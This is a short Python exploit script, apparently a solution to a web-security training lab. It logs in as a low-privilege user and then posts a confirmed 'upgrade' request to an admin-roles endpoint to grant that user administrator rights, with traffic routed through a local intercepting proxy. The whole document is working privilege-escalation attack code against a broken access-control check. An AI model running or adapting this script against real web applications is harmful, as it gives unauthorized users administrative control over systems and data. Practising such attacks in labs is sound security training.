import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def access_control(s,url):
	data={'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		data={'action':'upgrade','confirmed':'true','username':'wiener'}
		res=s.post(url+'/admin-roles',data=data,verify=False,proxies=proxies)
		if '200' in str(res.status_code):
			print("[+] User upgraded with administrator privileges")
		else:
			print("[-] Could not upgrade user")
			sys.exit(-1)
	else:
		print("[-] Failed to login")
		sys.exit(-1)
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	access_control(s,url)
